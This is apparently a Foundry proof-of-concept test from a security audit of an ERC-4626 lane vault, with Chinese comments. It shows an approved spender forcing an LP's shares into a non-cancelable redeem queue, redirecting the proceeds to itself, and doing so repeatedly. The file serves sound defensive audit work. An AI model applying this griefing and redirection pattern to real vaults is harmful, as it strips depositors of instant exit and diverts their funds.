// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { Test } from "forge-std/Test.sol";
import { IERC20 } from "openzeppelin-contracts/contracts/token/ERC20/IERC20.sol";

import { LaneVault4626 } from "../../src_fixed/LaneVault4626.sol";
import { LaneQueueManager } from "../../src_fixed/LaneQueueManager.sol";
import { MockERC20 } from "../mocks/MockERC20.sol";

/// @title POC TM-10 — 强制入队 griefing（含收款人重定向）
/// @notice `requestRedeem(shares, receiver, owner)` 只要拿到 owner 的 allowance，就能：
///           ① 把 owner 的份额强制托管入队（不可取消，立刻丧失即时退出权）；
///           ② 把 `receiver` 指定为任意地址（包括发起者本人），赎回收款直接被改写。
///
/// @dev 前提诚实说明：allowance 本身就是"可动用份额"的授权，所以 ② 并非越权，而是同一个权力的另一种表达；
///      真正新增的是 ① —— 授权方**原本可以随时立即赎回**，被强制入队后只能等队列处理，
///      并因此暴露在 TM-05 队首阻塞与 TM-03 楔子之下。
///
///      现状预期全部 GREEN。
contract POC_TM_10_ForcedEnqueue is Test {
  LaneVault4626 internal vault;
  LaneQueueManager internal queue;
  MockERC20 internal asset;

  /// @dev 扮演"被授权的周边合约"（聚合器 / 路由 / 被攻破的 spender）
  address internal constant SPENDER = address(0x5EED);
  address internal constant LP = address(0xB0B);

  uint256 internal constant DEPOSIT = 100_000e18;

  function setUp() public {
    asset = new MockERC20("Mock LINK", "mLINK");
    vault = new LaneVault4626(IERC20(address(asset)), "Lane Vault LP", "lvLP", 2 days, address(this));
    queue = vault.queueManager();

    vault.setPauseFlags(false, false, false);

    asset.mint(LP, DEPOSIT);
    vm.prank(LP);
    asset.approve(address(vault), type(uint256).max);
    vm.prank(LP);
    vault.deposit(DEPOSIT, LP);

    // LP 曾为"聚合器"授权（常见形态：无限授权）
    vm.prank(LP);
    vault.approve(SPENDER, type(uint256).max);
  }

  /* ------------------------------------------------------------------ */
  /* 用例 1：强制入队 → 即时退出权被剥夺（即使流动性充裕）               */
  /* ------------------------------------------------------------------ */

  function test_POC_TM10_forcedEnqueueRemovesInstantExit() public {
    uint256 shares = vault.balanceOf(LP);

    // 入队前：流动性充裕，LP 可立即全额退出
    assertEq(vault.availableFreeLiquidityForLP(), DEPOSIT, "plenty of free liquidity");
    assertEq(vault.maxWithdraw(LP), DEPOSIT, "LP could exit instantly");

    // SPENDER 代 LP 发起入队（收款人写 LP 本人，看起来"无害"）
    vm.prank(SPENDER);
    uint256 id = vault.requestRedeem(shares, LP, LP);

    emit log_named_uint("requestId               ", id);
    emit log_named_uint("LP shares after         ", vault.balanceOf(LP));
    emit log_named_uint("LP maxWithdraw after    ", vault.maxWithdraw(LP));
    emit log_named_uint("available liquidity     ", vault.availableFreeLiquidityForLP());

    assertEq(vault.balanceOf(LP), 0, "shares escrowed into the vault");
    assertEq(vault.maxWithdraw(LP), 0, "instant exit right gone despite ample liquidity");
    assertEq(queue.pendingCount(), 1, "request is queued and non-cancelable");

    // 逃生口：没有。赎回直接失败。
    vm.prank(LP);
    vm.expectRevert();
    vault.redeem(shares, LP, LP);

    // 只能等 OPS 处理（liveness 依赖）
    uint256 processed = vault.processRedeemQueue(10);
    assertEq(processed, 1, "only the operator can complete it");
  }

  /* ------------------------------------------------------------------ */
  /* 用例 2：收款人可被发起者重定向                                      */
  /* ------------------------------------------------------------------ */

  function test_POC_TM10_receiverCanBeRedirectedToCaller() public {
    uint256 shares = vault.balanceOf(LP);

    vm.prank(SPENDER);
    uint256 id = vault.requestRedeem(shares, SPENDER, LP); // 收款人 = 发起者

    (, address owner, address receiver, uint256 reqShares,) = _snapshot(id);
    emit log_named_uint("queued shares           ", reqShares);

    assertEq(owner, LP, "owner recorded as the LP");
    assertEq(receiver, SPENDER, "receiver redirected to the spender");

    vault.processRedeemQueue(10);

    emit log_named_uint("spender received        ", asset.balanceOf(SPENDER));
    assertApproxEqRel(asset.balanceOf(SPENDER), DEPOSIT, 2e16, "proceeds land on the spender, not the LP");
    assertEq(asset.balanceOf(LP), 0, "LP receives nothing");
  }

  /* ------------------------------------------------------------------ */
  /* 用例 3：重复骚扰 —— 重新入金后再次被强制入队                        */
  /* ------------------------------------------------------------------ */

  function test_POC_TM10_repeatedHarassment() public {
    for (uint256 round = 0; round < 3; round++) {
      uint256 shares = vault.balanceOf(LP);
      if (shares == 0) {
        vm.prank(LP);
        vault.deposit(10_000e18, LP); // LP 重新入金
        shares = vault.balanceOf(LP);
      }

      vm.prank(SPENDER);
      vault.requestRedeem(shares, LP, LP);
      assertEq(vault.maxWithdraw(LP), 0, "instant exit removed again");

      vault.processRedeemQueue(10); // 运营者收拾一次
    }

    assertEq(queue.pendingCount(), 0, "queue drained by operator each round");
  }

  function _snapshot(uint256 id)
    internal
    view
    returns (uint256 requestId, address owner, address receiver, uint256 shares, uint64 enqueuedAt)
  {
    LaneQueueManager.RedeemRequest memory r = queue.getRequest(id);
    return (r.requestId, r.owner, r.receiver, r.shares, r.enqueuedAt);
  }
}
